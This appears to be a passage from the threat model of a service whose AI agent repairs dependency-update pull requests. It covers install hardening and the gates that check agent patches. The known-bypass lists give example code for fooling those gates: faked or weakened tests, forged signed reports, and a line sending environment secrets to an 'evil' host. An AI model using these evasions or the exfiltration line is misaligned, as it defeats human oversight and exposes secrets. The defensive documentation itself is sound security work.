| T34 | Operator machine | A web page points its own name at the service's address (DNS rebinding) and reads `/healthz` or `/metrics` through the browser. | The browser still sends the page's name as Host. Both routes answer only `127.0.0.1`, `localhost` and `[::1]`; any other Host, none, or two of them gets 403 (`src/ddra/app/host_check.py`). `DDRA_METRICS_HOSTS` adds exact names for a Prometheus server, for `/metrics` only; wildcards, suffixes and other bad entries stop the start, and `X-Forwarded-Host` is never read. For a listed name the guard is off, so list only names no outsider controls in DNS. This is not access control: a client that reaches the port can send any Host. `/metrics` holds counts, ages, money totals and our own finding codes, no repository names. |
| T35 | CI / GitHub | The optional status check (`DDRA_STATUS_CHECK`, off by default) needs the App permission `checks: write`. A stolen installation token could then make a check of any name with `success` on any commit of the repo, and so pass a required check that is not tied to an App. Or our own check is taken for an approval, or for CI. | Off by default: `ddra-setup-app` asks for the permission only with `--status-check`, and `ddra-admin doctor` warns when it is there and the setting is off. GitHub lets an App change only its own checks. In the branch rule, set the expected source App of each required check; then a check by our App does not count for it. The service writes only `queued`, `in_progress` and `neutral`, never `success`, and no button (`src/ddra/status_check/view.py`). The text is fixed, with known reason codes and the proposal link. The status check is left out of the CI reading, told by our App's id and its exact name, so other checks of an App shared with a CI tool still count. Its webhooks wake no run (`src/ddra/github/own_checks.py`). Left: with the permission on and a required check not tied to an App, a stolen token can fake that check. Also left: in a repo with no CI, an automerge tool may take our `neutral` check for passing CI ([OPERATIONS.md](OPERATIONS.md#the-status-check)). |
| T36 | Repo content / model provider | A secret committed to the repository, or printed by its tests, is sent to the model provider and kept in our database. | Files whose name says they hold a secret (`.env`, private keys, key stores, credential files), and what a link with such a name points at, cannot be read or searched by the model (`src/ddra/core/secret_paths.py`). In everything else it gets (files, search results, test output, the test command), private key blocks, tokens with a known prefix, JSON web tokens, npm registry credentials and random-looking passwords in URLs are replaced by `[secret removed by ddra]` (`src/ddra/core/secret_text.py`). So are the values of the repository's own secret files, when they mix letters and digits and stand under a name such as `API_KEY` or look random; hosts, paths and other values made of words are left alone (`src/ddra/core/secret_values.py`; files up to 2 MB, at most 2,000 values). An edit is matched against the masked text, so it can neither touch a hidden value nor be used to guess it. Test output is masked before it is recorded. This is a net with holes. Not masked: a secret of no known form in an ordinary file (`password = "..."`), since hiding such lines would break repairs of tests; a value of a secret file that is short, has no digit, or is printed in another encoding; the names of files and tests; and the patch we record and show, which holds the changed files as they are. It is also no wall against code: a test, or a patch the model writes, can open `.env` in the sandbox and print it in another form (base64, one letter a line), which goes back to the model. Do not keep live secrets in a repository the App is installed on. |
| T37 | Service / those who check records | A signed approval record says something false, or a check of one is fooled. | Off by default. The service signs only what its own rows say, and makes no record when a row is missing, does not match its hash or does not fit the others (`src/ddra/attest/facts.py`). The key must be readable by its owner only, and is in no log, error or row. `ddra-admin attest verify` reads the record as strict JSON after the signature is verified, and compares the pushed commit's own objects, each hashed again. git runs on an empty repository of ours, so a hostile checkout's config, hooks, filters, replace refs and promisor remotes are not used, with limits on size, count and time (`src/ddra/attest/git_objects.py`). Left: whoever has the key can sign anything, and whoever can write to the database can have a false record signed; the approver does not sign, so a stolen GitHub account gives a good record; nobody outside confirms the time; git itself unpacks the untrusted objects; SHA-1 collisions are not looked for ([ATTESTATION.md](ATTESTATION.md#what-it-does-not-prove)). |

## Repo install settings we honour

The install leaves out every `.npmrc`, `.yarnrc`, `.yarnrc.yml` and `.yarnclean` (T7). These are the narrow
exceptions.

### legacy-peer-deps (npm)

Some repos only install with npm's `--legacy-peer-deps`. Their CI passes the flag, or their root `.npmrc` sets it.
`src/ddra/sandbox/peer_deps.py` reads this one setting from the base tree (the PR head as checked out, before
any agent edit): a top-level `legacy-peer-deps=true` in the root `.npmrc`, or a command in a CI workflow under
`.github/workflows/` whose own words are `npm ci`, `npm install` or `npm i` with the flag. The workflow match is a
heuristic that errs towards missing the flag: `echo npm ci ...`, `npx npm ...`, `sudo npm ...`, `CI=1 npm ...` and
commands continued on the next line do not count. Files over 256 KB and lines over 4 KB are not read, so the scan
stays linear in the file. Every other `.npmrc` key is ignored, and the `.npmrc` itself still stays out of the install. If
either source asks for it, the sandbox runs `npm ci ... --legacy-peer-deps`. Yarn v1 does not install peers, so
yarn is unchanged.

- **What it changes.** npm stops treating peer dependencies as part of the tree it checks against the lockfile.
  A lockfile whose peer ranges conflict, which plain `npm ci` refuses, now installs. npm may also leave out a
  package that only a peer range needs.
- **What it does not change.** It adds no registry, host, credential or script setting. The user and global npm
  config still point at paths that cannot exist, `--ignore-scripts` stays on, and the egress proxy still allows
  only the npm registry.
- **Why the lockfile checks still bound it.** `npm ci` installs from `package-lock.json`. After the install,
  `src/ddra/sandbox/install_record.py` still requires every package npm recorded to be in `package-lock.json`
  with the same `resolved` and integrity, and every installed `package.json` to match the lockfile entry at its
  path. So the flag can make npm install fewer of the pinned packages, or accept a pinned set with conflicting
  peers. It cannot add a package the lockfile does not pin.
- **Who can turn it on.** The repo's own committed files. The agent cannot write `.npmrc`, JSON, YAML or CI files
  (T12). A PR that changes a `.npmrc` goes to a human (`npmrc_changed`). A PR that only adds the flag to a
  workflow line is not flagged; the bounds above still hold for it.
- **Where it applies.** Shadow mode and the live service share one install path (`sandbox.checks.install`), and
  both use the flag. Scoping it to shadow would make shadow grade an install the service would not run. The
  real-case validator (`src/ddra/bench/real/validate.py`) picks the same installer, so it uses the flag too.

### yarn bundled dependencies

Some packages ship their dependencies inside their own tarball (`bundleDependencies`). `npm` is one: its tarball
holds its dependencies under `node_modules/npm/node_modules`. yarn v1 unpacks them there. `yarn.lock` pins the
parent with its integrity but does not list what is inside its tarball, so the pin check refused them.

`src/ddra/sandbox/yarn_bundled.py` lets such a package pass only when all of this holds for an enclosing package P:

- P's name and version are a `yarn.lock` entry with an integrity hash.
- yarn's cached copy of P's tarball (read back from the run's deps volume, `src/ddra/sandbox/yarn_cache.py`)
  hashes to that integrity, with the strongest algorithm the entry lists.
- That tarball's `package.json` is byte for byte P's installed one, and it declares `bundleDependencies`.
- Every file of the package's folder is in that tarball at the same place under P, with the same sha256, and the
  folder holds no other file and no link.
- Every file in the package's own `node_modules` is in that tarball at that path with the same sha256, or lies
  under a nested package folder that is itself pinned or passes this same check. A loose file, a folder with no
  `package.json`, or a link there fails.

Anything else that `yarn.lock` does not pin is still refused. Separately, every entry in yarn's cache must be a
`yarn.lock` package, by `resolved` URL and version (`src/ddra/sandbox/yarn_fetched.py`), so a package yarn
fetched outside the lockfile fails the install. At most 16 bundling parents are read back per install; past that
nothing more passes. A read from the deps volume that fails raises, so the install ends with an error and
nothing is exported.

- **Why trusting them equals trusting the pinned parent.** The bundled packages are bytes inside the parent's
  tarball, and the parent's integrity hash covers every byte of it. The check reads the tarball itself, so it
  does not take the installed files or the cache's word for it.
- **Why the declared list alone is not enough.** yarn v1 fetches a declared bundled dependency the tarball does not
  ship, live and unpinned (review finding P4). Such a package is not in the tarball, so it stays refused.
- **Why the package need not be named in the list.** npm packs the bundled names and everything they depend on.
  `npm` 10.9.11 lists 68 names and ships 174 top-level packages. The hash covers all of them.
- **Who could write there during the install.** Install scripts are off (`--ignore-scripts`), and the preflight
  refuses git dependencies, whose `prepare` would run, so no package code runs during the install. yarn itself
  writes under P twice over, though: it unpacks P's tarball, and its linker can merge another package into a
  bundled folder. The security checker showed this (round 2, S1): P bundles q 1.0.0 and depends on q ^1.0.0, the
  root pins q 2.0.0, and yarn `--frozen-lockfile` fetched q 1.2.0 live and merged its files into
  `node_modules/P/node_modules/q`, keeping the bundled `package.json`. Three checks now refuse that install: the
  cache check (q 1.2.0 is not in `yarn.lock`), the per-file check (the folder holds files the tarball does not),
  and the `.yarn-integrity` check. `tests/sandbox/test_yarn_bundled_deps.py` runs that case with the real yarn.
- **File modes are not compared.** Only paths and contents are. Install scripts are off, so nothing at install
  time changes a mode.
- **A pinned copy unpacked on top of a bundled one.** P bundles N and depends on N with a range. When yarn.lock
  gives that range another version and yarn cannot hoist it, yarn unpacks it into `P/node_modules/N`. It keeps
  every bundled file and adds the files only the pinned version has. The per-file check used to refuse this
  (shadow case web-threeds#46: `npm` 10.9.4 bundles chalk 5.4.1, yarn.lock gives `chalk ^5.4.1` 5.6.2, and the
  folder got five files only 5.6.2 ships). Now such a folder passes only when N sits right under P, P's own
  `package.json` gives N one range, yarn.lock has exactly that `N@range` entry with an integrity, a cached
  tarball hashes to it, every bundled file is unchanged, and every added file is in that tarball with the same
  sha256 (`src/ddra/sandbox/yarn_overlay.py`). So every byte still comes from a tarball yarn.lock pins. The S1
  case above stays refused: yarn.lock has no entry for P's `q ^1.0.0`. At most 16 such copies are read back per
  install, and only the hashes of the added files are kept. Past the cap, or with no cached tarball that matches,
  the install fails and its message says which.
- **Where it applies.** Like legacy-peer-deps, this is the shared install path: the live service, shadow mode and
  the bench all use it.

## Python projects (uv, pip)

The same boundaries apply. What is new is the install surface: a Python install can run code from the network in
more ways than `npm ci --ignore-scripts`.

| # | Boundary | Threat | Control |
|---|---|---|---|
| P1 | Repo content | A package is a source distribution (sdist). Installing it runs its build backend (`setup.py`, a PEP 517 backend), which is attacker code with network access during the install. | No build at all: `uv sync --no-build`, `pip --only-binary=:all:`. A package with no wheel stops the install; the run ends `NEEDS_HUMAN needs_build`. A changed uv.lock entry with only an sdist is refused in preflight (`needs_build`). |
| P2 | Repo content | The project's own build backend runs when the project is installed (editable or not). | The project is never installed: `--no-install-project` for uv, and pip installs only the requirement files. Tests import the project from the work tree (`PYTHONPATH` = `src/` and the root). A project that only works when built fails its base tests and ends `base_already_red`. Its name and version alone are written into the environment (P18). |
| P3 | Repo content | The repo points the installer at another index or a local path: `uv.toml`, `[tool.uv]` index settings, `pip.conf`, `PIP_*`, `--index-url` or `--find-links` in requirements, `git+`/URL/path/editable requirements. | `UV_NO_CONFIG=1`, `PIP_CONFIG_FILE=/dev/null`, `pip --isolated`; those files are left out of the install volume; the index is passed as `https://pypi.org/simple`. Preflight refuses a changed uv.lock entry whose source is not `registry = "https://pypi.org/simple"` or whose files are not on `files.pythonhosted.org`, and any new requirements line that is a URL, path, VCS, `-e` or an index option (`non_registry_resolved`). A PR that changes `[tool.uv]`, `uv.toml`, `pip.conf` or `.python-version` goes to `NEEDS_HUMAN` (`python_config_changed`). |
| P4 | Network | The install reaches a host other than PyPI. | The per-run proxy allows exactly `pypi.org:443` and `files.pythonhosted.org:443` for a Python install, and nothing else. npm runs keep `registry.npmjs.org:443` only. Tests run with `--network none`. |
| P5 | Repo content | A tampered file is served for a pinned version. | uv.lock entries must carry `sha256` hashes (`missing_integrity` otherwise). For pip, hashed requirements install with `--require-hashes --no-deps`. A bump PR whose new requirement lines have no hash goes to `NEEDS_HUMAN missing_integrity` in preflight: pip without hashes only has TLS to PyPI. |
| P6 | Repo content | The PR changes what "the tests" mean: pytest options, `conftest.py`, collection hooks. | `[tool.pytest.ini_options]`, `pytest.ini`, `[tool:pytest]` in setup.cfg, `[pytest]` in tox.ini and every `conftest.py` must be the same in head and base (`pytest_config_changed`). `requires-python` too (`engines_changed`). |
| P7 | Model output | The agent weakens the tests or the import system. | Write allowlist: `.py` and `.pyi` only; never `conftest.py`, `pyproject.toml`, `setup.*`, `tox.ini`, `noxfile.py`, locks, requirements, `sitecustomize.py`, `usercustomize.py`, `*.pth`, `site-packages/`, hidden folders or top-level `scripts/`. Patch integrity (`security/py_integrity.py`): added skip/skipif/xfail/`pytest.skip(`/`importorskip`, fewer asserts, trivial asserts, an early `return` or `pass` at the top of a test, `if False:`, a monkeypatch or `mock.patch` of a project module, `sys.modules[...] =`, `pytest_*` hooks and `pytest_plugins` in any file, a new `__init__.py` or a module named like the bumped package (shadowing), `os._exit`/`sys.exit`, network or process access added to source, and non-ASCII characters in code. |
| P8 | Repo content | Interpreter start-up files run code before the tests. | `sitecustomize.py`, `usercustomize.py` and `*.pth` are refused for the agent. The venv is installed only from the lock. Gap: a `.pth` file inside an installed wheel runs at start-up; that is the package's own code, the same trust as importing it. |
| P9 | Repo content | Repository code runs during the install by being imported: pip and venv ran with the repo as the working directory, so a root `venv.py` or `logging.py` was imported (found by the checker, 2026-12-14). | Every install-time Python runs isolated (`python3 -I -m venv`, `venv/bin/python -I -m pip`: no cwd, `PYTHONPATH` or user site on `sys.path`), from `/tmp`, not the repo, with requirement files named by absolute path. uv runs with `--project /sandbox/repo` from the same working directory. A Docker test plants `venv.py`, `logging.py`, `optparse.py`, `email.py` and `ensurepip.py` with a canary and checks that none ran. |
| P10 | Repo content | A requirements file in the BASE builds repo code: `-e ./pkg`, `--no-binary` (overrides our `--only-binary`), `--find-links ./dist`, `--no-index`, a path, URL or VCS line. The PR-diff check alone missed these because the base was trusted. | Every line of every file pip reads is audited, base and head (`layout.audit_requirements`): only `name==version` with extras, markers and `--hash`, and `-r` / `-c` naming another root file, which is read the same way. Anything else is `requirements_option_refused` before any container starts. The lines are read exactly as pip reads them (join continuations first, except after a comment line, then strip comments; ported from pip 25.0.1 and checked against pip 25.0.1 and 26.3 in the pinned images on a corpus of tricky files): the second checker hid `-e ./evil` after `# note \`. A pin whose version is not PEP 440 (`six==1.16.0.zip`, read by pip as a path) is refused. Before any line is read, a file with a BOM, a PEP 263 `coding:` declaration in its first two lines, or bytes that are not UTF-8 is refused (`requirements_encoding`, base and head): pip decodes such files otherwise (the third checker hid `-e` behind `# coding: utf-7` and `unicode_escape`); the corpus test feeds bytes through pip's own decoder in the 3.11 (pip 24.0), 3.12 and 3.14 images. |
| P11 | Repo content | A uv workspace member (or a path/editable source) is built even with `--no-build`, and it is repo code. | The whole uv.lock is checked, not only changed entries: any package not from `registry = "https://pypi.org/simple"`, other than the root (`virtual`/`editable = "."`), is `non_registry_resolved`. The install also passes `--no-install-workspace` (a Docker test forces a member past the check and shows it is not built). `--no-sources` was tried and is refused by uv 0.13.13 together with `--frozen`; under `--frozen` the lock alone decides sources. |
| P12 | Model output | Test weakening hidden behind aliases and indirection: `from pytest import mark as m`, `getattr(m, "skip")`, `vars(pytest)["skip"]`, `exec(...)`, `importlib.import_module(...)`, a hook assigned (`pytest_x = lambda ...`) or set through `globals()[...]`, `if 1 < 0:` around asserts, a `return` after the first statement, and `os._exit` in non-test source the tests import (14 of the checker's 25 patches got through the regex rules). | `security/py_ast.py` reads each patched file's syntax tree: imports, assignments, `getattr`/`vars`/`__dict__` with a literal, `import_module`/`__import__` with a literal, and `from x import *` are resolved to qualified names; skip/xfail/SkipTest/skipTest (tests), exec/eval/compile/`__import__`/importlib loaders (tests; the first four anywhere), process exit/signal/atexit (ANY file), `pytest_*` and unittest module hooks (any file, any binding), asserts under a constant condition, statements after `return`/`raise`, and the assertion count are compared base vs patch. A file over 512 KB, nested past 60 levels (a linear pre-scan) or that does not parse is `python_unreadable`: a human reads it. Shadowing: a new module or new folder named like the standard library, pytest and its imports, or anything installed (the snapshot's site-packages, else the lock's names) is `package_shadowed`, at any depth. Limits: resolution is per file and flow-insensitive; a name built at run time from data (`getattr(x, input())` on a module that is not pytest/unittest/os/sys) is not resolved, and a cross-module alias (a helper module re-exporting `pytest.skip` under another name, then imported by the test) is seen only as an ordinary import. |
| P13 | PR content | The PR changes how the tests run: edits `.github/ddra.toml` or the runner script it names, so a broken change passes. | The config is read from base only. The config file and every command argument that is a repo file must be byte-identical in base and head (`repo_config_changed`), and the agent may not write them. The command is an argv list run without a shell, network or secrets. Only three command forms are accepted, and the runner's own arguments are allow-listed (`ecosystems/python/runner_args.py`): pytest gets output, stop-early and `-k`/`-m` selection options and plain relative test paths, never `-p`, `-o`/`--override-ini` (`-o addopts=-pmod` loaded a repo module as a plugin), `-c`, `--rootdir`, `--confcutdir`, `--pyargs`, `--import-mode` or `-W`; unittest gets `discover -s/-t/-p` and dotted `test*` names. A script path must be relative and equal to its normpath (`tests//run.py` was pinned under one name and writable under another). |
| P14 | Dependency code | Building an sdist runs its build backend (`setup.py`). | Only sdists unchanged from base (same name, version, hash) are built; a new or changed one is `needs_build`. Fetched by hash through the PyPI-only proxy; built in a container with `--network none`, no secrets, no repo code on `sys.path` (`-I`, working directory `/tmp`), pinned setuptools, the deps volume read-only and an empty output volume; every wheel is then checked against the pins (name, version, one each, nothing else) and installed offline. A malicious base sdist still runs in that container and its wheel's contents are installed; the same package already runs in the project's own CI. |
| P15 | PR content | A pin file the tests never install is bumped, and a green run is read as covering it. | A changed requirements or constraints file outside the install inputs is `bump_outside_test_env`, with the file named. |
| P16 | Model output | The agent changes the test runner instead of the tests (second checker, N01 to N14): replaces `TestCase` methods, `builtins.AssertionError`, a trace hook or `PYTEST_ADDOPTS` from source, exits through `os.exec*`/`subprocess`/`pty` or a `sys.modules`/`__builtins__` lookup, builds a skip mark from strings, or swallows failures (`suppress(AssertionError)`, `except AssertionError`, a tuple assert). | `py_ast` resolves `sys.modules['x']`, `__builtins__['x']`, `x.__getattr__('y')` and strings joined from constants; a computed key on those is counted. `os.exec*`, `spawn*`, `posix_spawn`, `system`, `popen`, `fork`, `subprocess`, `pty`, `multiprocessing` are process exits (any file). A store, `setattr` or `delattr` on `builtins`, `unittest`, `pytest`, `_pytest` or `pluggy`, any `failureException` store, `sys.settrace`/`setprofile`/`addaudithook` and a write of a `PYTEST*`/`PYTHON*` environment variable are `test_runner_patched` (any file). `suppress` or `except` of AssertionError/Exception/BaseException and always-true asserts in tests are `assertion_weakened`. Then, in the sandbox, the runtime runner check (`test_runner_tampered`: runner entry points changed at session end) and the per-test outcome check (see "The Python gates are heuristics too"). |
| P17 | Model output | Non-test source monkey-patches an object it did not create, through a loop variable, a parameter, `type.__setattr__`, a subscript or anything else the alias resolver cannot follow (third checker, [check-py3.md](reviews/check-py3.md) item 3: seven forms, labelled V0 to V6 here and in `tests/unit/security/test_py_ast.py`; the report does not number them). | `security/py_foreign.py`: a write is an attribute store or delete, `setattr`/`delattr`, any `__setattr__`/`__delattr__` call, or a store into `vars(x)` / `x.__dict__`. It is the module's own only when the object is `self`/`cls` (first parameter of a method), `super()`, or a name whose every binding in its scope is a `def`, a `class`, a literal or a call of a class defined in the file. A count above base is `foreign_attribute_write` (NEEDS_HUMAN). Measured: 0 false positives on the 46 injection twins, the 46 clean repairs and the synthetic Python suite; but such writes are common in real code (7 to 30% of files in httpx, pydantic, dbos, packaging and click have at least one), so a real repair that sets a library option this way goes to a human. Also counted, in any file: a store into `globals()`, `vars()` or `__builtins__`, and any use of `setattr`/`delattr`/`__setattr__`/`__delattr__` other than a direct call (fourth checker, N3 and N6). In test files (which patch objects on purpose) a write counts only when its object leads to `_pytest`, `pytest`, `unittest` (not `unittest.mock`) or `doctest` (C3); whether a file is a test file is decided from its path and its BASE content, never from what the patch adds. Known bypasses remain (N1, N2: "Known limits"). |
| P18 | Repo content, model output | The project's own name and version, written into the environment so `importlib.metadata` finds the project, are used to replace a package, load repo code, write outside the folder, or tell the checks different things. | Only a name and a version, read as data from `pyproject.toml` (`ecosystems/python/project_metadata.py`); no build backend and no repo code runs. The name must be a plain PyPI name and the version PEP 440, both at most 100 characters; anything else writes nothing. They reach the container as JSON in the environment, never in a command. An installed package of the same name always wins, whatever its version. Entry points are never written, for any group: pytest loads `pytest11` by itself, other installed tools load their own groups, and each entry names repo code. A symlinked or over 1 MB `pyproject.toml` is not read. It is written once per install, in a container with no network, from the tree without the agent's edits (the agent may not write `pyproject.toml` either), and every check mounts the environment read-only. So the agent cannot change it. The checks of a repair round share one install; each verification check (base, head, patched) does its own. The same input gives the same metadata, so they are equal unless the PR itself changes the name, the version or the build settings, or adds a package of that name. |

What the agent could gain from P18: tests that stopped at `PackageNotFoundError` now run, so more of its code runs in
the check container, under the same limits as before. It can read the name and version, which are in the repository
anyway. A dynamic version is the marker `0.0.0+ddra.unknown`, so code that compares its own version sees a very low one.

Gaps: the rules read code with Python's tokenizer and regexes, so a determined patch can hide behaviour the same
way as in JS (see below). `exec` of a computed string, attribute access by `getattr`, and changes in what a fixture
returns are not followed. The sensitive-package rule lists npm names only.

## The gates are heuristics

The patch gates (egress rules, test-weakening rules, hidden and look-alike characters, long lines, the write
allowlist) are text patterns over JavaScript with comments and strings removed. They are not a parser and they do
not run the code. They catch the forms we and an agent security review ([reviews/review-security.md](reviews/review-security.md))
thought of, and each is tested
(`tests/unit/security/`, `tests/unit/test_gate_composition.py`), but they have known bypasses and certainly unknown
ones. Examples that pass every gate today:

- Egress through a name the rules do not list: `require('fs').readFileSync(os.homedir() + '/.ssh/id_rsa')` in a
  source file (`fs` and `os` are allowed, because real repairs use them); the constructor chain
  (`[].constructor.constructor('return fetch')()`, `(async () => {}).constructor(code)`); a global reached through
  an object other than `globalThis`/`global`/`window` (`self`, `this` at module top in a script); code passed as a
  string to `setTimeout`/`setInterval`.
- Test weakening by changing what a test checks rather than how: `expect(f()).toBe(1)` changed to
  `expect(f()).toBe(f())`, or a test helper that a test calls changed to return early. Also: a catch that only
  names the error (`catch (e) { e; }`), a nested method reassigned (`assert.strict.equal = ...`), a condition that
  is constant but not literal (`if (Date.now() < 0)`), and a skip reached through a computed alias
  (`const m = 'sk' + 'ip'; const t = it; t[m](...)` is caught, `Reflect.get(it, m)` is not). Bracket or `Reflect.set`
  assignment (`assert['strictEqual'] = ...`, `globalThis['it'] = ...`). A custom matcher that always passes
  (`expect.extend({ toWork: () => ({ pass: true }) })`), and `jest.mock`/`vi.mock` of the module under test, which
  replaces the code being tested with a stub.
- Lexing limits: the lexer guesses whether `/` starts a regex from the previous token, gives up on a regex literal
  longer than 1,000 characters or after one failed guess on a line (it then reads `/` as division), and blanks
  template literals nested more than 16 deep. A misread hides or exposes code on that line only, and a changed line
  over 300 characters goes to a human anyway. That is the main lexer, which the blocking rules use. The
  expected-value check has its own lexer, which fails differently (see below).
- A test file that adds `require('https').get('https://evil/?' + JSON.stringify(process.env))`: test files that
  declare tests are exempt from the egress rules (T27).
- Skips built at run time, in part. A computed key in a test call's options (`{ ['sk' + 'ip']: true }`,
  `{ [k]: true }`) goes to a human. `.each(<non-literal>)` (a variable or a call) goes to a human only when the same
  file loses a literal table or test calls, so `it.each(cases)` over a table kept elsewhere stays quiet. Not caught:
  options held in a variable, `Object.fromEntries`, `test['each']`, `.each` through an alias (`const t = it`; the
  alias rule catches the alias, not its later use), and a literal table changed to `it.each([...[]])` or a
  `String.raw` template. `process.exitCode = 0` in a source file is not flagged, on purpose (real CLIs set it).
- Some changed expected values. `expected_value_changed` keys each assertion on what it checks, with trivial
  wrappers removed, and pairs the old and new assertions per site. It catches a wrapped actual side, a looser or
  negated matcher, chai, Python's reversed `'y' == f()`, `pytest.approx`, and a changed, deleted or replaced row in
  an `.each` or `parametrize` table whose last column is named as the expected value. Same-value rewrites (quote
  style, `1_000`) do not fire. Since the change after v0.4.0 it also catches an assertion whose tested side and
  literal expected value both changed (`expect(f().replace(/\s+/g, ' ')).toBe('new')`), anywhere in the same file. It
  misses: the old assertion kept in a function that never runs while the new one is in the test, a changed tested side
  that keeps its expected value, a rewritten assertion next to an added one that still expects the old value, a
  rewritten assertion whose old value was computed, an expected value held in a variable (`const want = ...`), a
  rewritten assertion whose new expected side is not a plain literal (`String('x')`, `'x' as any`) or whose form the
  reader does not know (`toBeTruthy()`, `assert(a === b)`, `?.toBe`, `['toBe']`, an alias of `expect`), a rewritten
  assertion next to one that expects a constant which only looks like the old value (shadowed, or bound in a comment),
  a helper that wraps the assertion, and snapshot files (which the agent's write policy refuses). Under `approve_first` a miss means
  no warning at all.
- The expected-value check is switched off for a whole file by a regex with a quote. Its lexer
  (`src/ddra/security/expected_js.py`) does not know regex literals, so a regex that holds one quote character, or
  an apostrophe in JSX text, makes it give up on the whole test file, and that file then gets no
  `expected_value_changed` finding at all. Real test files do this (7 of 317 distinct JS/TS test files in the
  benchmark checkouts), and a patch can add such a line itself. Found by the second review (Dec 2026); not fixed:
  the published numbers and the hold-out run were measured on these gates.
- Skips the rules do not spell out. The skip rules match spellings, not behaviour. The second review found
  spellings that turn a failing suite green in real runners (node:test, jest, vitest, mocha) with no finding, in
  these classes: a skip, todo or failing option whose value is an expression rather than a literal; a skip called
  on the test context under another parameter name; the test function reached through a renamed import,
  destructuring, parentheses or a comma expression before a modifier; options or flags set on an object after it is
  created; and runner-specific forms such as an empty table, an expected-failure option or a test body that is not a
  function. Not fixed: more spelling rules would keep leaking; a per-test outcome check (below) is the real fix.
- A source file that swallows uncaught errors. A patch that adds a process-wide error handler to source code gives
  no finding. Where the test command runs a plain script rather than a test runner, a failing assertion can be
  swallowed and the run still exits 0. Test runners such as mocha and jest are not affected.
- **The npm per-test check covers only some repos.** The per-test comparison (a test that passed must still pass, a
  broken one must pass and not be skipped) runs for pytest and unittest, and for npm repos whose `scripts.test`
  starts jest, vitest, mocha or node:test directly (see
  [The npm per-test check is evidence only](#the-npm-per-test-check-is-evidence-only)). Other npm repos keep the
  old check: nothing behind these rules notices an npm test that stopped running there. Under `approve_first` the
  human who reads the diff and approves its hash is the real control; under `auto` these heuristics would be the
  only one. `auto` is now off for every ecosystem ([auto is off](#auto-is-off)).

### The npm per-test check is evidence only

In plain words. The check is on (`NPM_PER_TEST_ENABLED` in `src/ddra/verification/npm_outcomes.py`) since
2026-12-16. It ran end to end in Docker on jest 30.5.2, vitest 5.1.2, mocha 12.0.3 and node:test, with node 24
(`tests/sandbox/test_npm_outcomes.py`). Not verified: node 18 and 20, older runner majors, and a Linux host under
gVisor. Where the reporter fails on base, the run falls back (item 5).

1. **What it does.** For `npm test`, ddra runs the repo's test runner itself (jest, vitest, mocha or node:test) with
   a reporter of its own and a small guard loaded before any repo code
   (`src/ddra/ecosystems/npm/reporters/guard.cjs`). The guard signs the report with a key the tests never see in
   their environment, so a report a test writes itself is no report. It also checks, on every runner event, that a
   list of runner and Node functions was not replaced.
2. **What it is for.** Evidence for the person who approves: a test that passed on base and fails or vanishes after
   the patch, or a guard that saw tampering, becomes a finding they read. It never allows a push on its own:
   `auto` is off for every ecosystem.
3. **How it runs in the sandbox** (`src/ddra/sandbox/npm_check_script.py`). The JS files come from a read-only
   volume mounted at `/ddra`. The check script takes the run's nonce out of its environment and makes a fresh key
   in the container (it never leaves it). It runs `npm test -- <our reporter flags>`, so npm runs the repo's own
   script with npm's own environment. npm's `node-options` setting loads the guard in the runner. The key is in a
   mode-600 file that the guard opens and removes before any repo code; the guard also takes its `--require` out
   of `NODE_OPTIONS`, so the tests see what they would see without the check. After the tests the script kills
   every process they left, then runs the summariser with an empty environment from `/` (nonce and key on its
   stdin) and prints our END line. Only stdout is parsed, and only its last two lines.
4. **It never changes the tests' own pass or fail (the exit code).** When no report comes back (the guard or our reporter failed, or the
   tests ended the run early), the check runs plain `npm test` again and takes its exit code; later checks of the
   same run (in the same worker process) go straight to plain `npm test`, so the suite runs twice once at most.
   For node:test the reporter flags go in `NODE_OPTIONS`, not after the script's file paths (node would read them
   as test arguments); the guard takes them out again, so a child node the tests start does not see them. A report on base but
   not on head or head + patch is `npm_report_missing`, a warning for the approver, not a block (the PR may change
   `scripts.test` or bump the runner to a major the reporter does not handle). Live Docker tests compare the exit
   code with the check on and off for each runner (`tests/sandbox/test_npm_outcomes.py`).
5. **When it does not run.** The old check (exit code plus the source checks) stays, with a notice to the approver,
   when `scripts.test` is not one runner started directly (a chain, a workspace, `npm run`, a pre/post script, a
   runner we do not know): `not_available_script_runner`; when nyc or c8 starts the runner:
   `not_available_coverage_wrapper`; and when the base run gives no report of ours (an older runner major, a setup
   the reporter does not cope with): `not_available_no_base_report`. None of these adds a per-test finding.
6. **Known bypasses.** Each is pinned by a test so a change is noticed. CI installs each runner at the pinned
   version and fails these tests instead of skipping them (`DDRA_REQUIRE_NPM_REPORTERS=1`).
   - Results made in worker or child processes (jest with workers, mocha `--parallel`, vitest, node:test) are not
     checked. A test file can rewrite its own results there: jest's `process.send`, vitest's worker RPC
     (`tests/unit/npm/test_known_bypass_npm_workers.py`). The report says `results_from_workers: true` then. A child
     that cannot run tests (`find`, `git`, `hg`, `watchman`, which jest starts to list files) does not set it, so a
     program the tests put on PATH under one of those names is not counted either.
   - In the runner's own process, tampering that is put back before the next event the reporter gets, patches of
     objects the guard does not watch, and reading the key from the process's memory (inspector, `/proc/self/mem`).
     The guard compares the events with a second source (mocha's own test state, jest's counts), so a simple flip
     is caught (`tests/unit/npm/test_guard_live_restore.py`), but a forgery that keeps both sources in step is not.
   - The node:test child-to-parent stream is not checked.
   - The tests run as the same user as the check script. They can read the nonce from `/proc/1/environ` and the
     key from the memory of a process that holds it. A process that starts before the runner's node and reads the
     key file first (for example a `script-shell` set in the base branch's `.npmrc`) could forge a signed report. A forged marker on stdout is not read, because our END line
     comes last and leftovers are killed first (`tests/sandbox/test_npm_outcomes.py`).
7. **Config files.** A file a base runner config points at (jest `globalSetup`, `setupFilesAfterEnv`, vitest
   `setupFiles`, a `.mocharc` `require`, or a file the config imports) runs at config or test time, so the agent
   may not change it (`src/ddra/ecosystems/npm/config_refs.py`). **This search is best effort.** It reads configs as
   text and does not run them, so some files that run before the tests stay open to the agent. The approver, who reads
   the diff, is the last control.
   - **Where it looks.** Runner configs by name and runner fields of `package.json`, in any folder; configs and files to
     load that a `package.json` script names (`jest --config`, `mocha -r`, `node --import`, `--setupFiles`), and
     `test/mocha.opts`; the files a config imports, read as configs too; and what all of these import.
   - **Limits.** It stops at 2,000 files, 15 MB of text or 3,000,000 names tried, and at a config, a `package.json` or a
     file it follows that is over 1 MB, or a `package.json` nested more than 200 levels deep. When it stops early, every
     JS or TS file is refused (fails closed). The agent is told which limit it was, and so is the person who gets the
     run in a hand-over comment.
   - **Missed in v0.1.0 to v0.4.0.** The model could edit a setup file that one of these forms names: a `.js` import of
     a `.ts` file (`import './h.js'` for `h.ts`); the second of two files one name fits; a folder with an index file
